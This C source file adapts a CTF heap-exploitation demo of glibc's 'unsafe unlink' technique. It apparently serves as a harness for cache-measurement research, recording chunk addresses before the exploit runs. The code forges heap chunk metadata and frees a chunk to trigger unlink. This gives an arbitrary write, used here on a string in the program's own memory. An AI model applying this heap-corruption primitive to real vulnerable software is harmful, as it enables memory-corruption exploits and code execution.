/* unsafe_unlink, adapted from
 * CTF-All-In-One/src/others/3.1.6_heap_exploit/unsafe_unlink.c
 * The target string is moved to a private page so its LLC state can be
 * attributed to this process. */
#include "staged.h"
#include <stdint.h>

uint64_t *chunk0_ptr;

int main(int argc, char **argv) {
    const char *out = argc > 1 ? argv[1] : "/tmp/staged_addrs.txt";
    staged_begin(out);

    int malloc_size = 0x420;      /* not tcache, not fastbin */
    chunk0_ptr = (uint64_t *)malloc(malloc_size);
    uint64_t *chunk1_ptr = (uint64_t *)malloc(malloc_size);

    char *victim = mmap(NULL, 1 << 12, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    strcpy(victim, "Hello!~");

    staged_addr("chunk0", chunk0_ptr);
    staged_addr("chunk1", chunk1_ptr);
    staged_addr("target", victim);
    staged_addr("bin", (void *)main);
    staged_ready();

    if (argc > 2) staged_wait_go(argv[2]); else staged_wait_flush();

    /* corrupt the fake chunk and chunk1 metadata only right before free(),
     * exactly like the original case; no libc calls in between. */
    uint64_t *hdr = chunk1_ptr - 2;
    chunk0_ptr[1] = chunk0_ptr[-1] - 0x10;
    chunk0_ptr[2] = (uint64_t)&chunk0_ptr - (sizeof(uint64_t) * 3);
    chunk0_ptr[3] = (uint64_t)&chunk0_ptr - (sizeof(uint64_t) * 2);
    hdr[0] = malloc_size;
    hdr[1] &= ~1;
    free(chunk1_ptr);                       /* trigger unlink */
    chunk0_ptr[3] = (uint64_t)victim;       /* chunk0_ptr -> victim */
    chunk0_ptr[0] = 0x4141414142424242LL;   /* arbitrary write */
    fprintf(stderr, "victim after: %s\n", victim);

    void *ptrs[] = {victim, chunk0_ptr, chunk1_ptr};
    staged_use(ptrs, 3, 3);
    sleep(30);
    return 0;
}
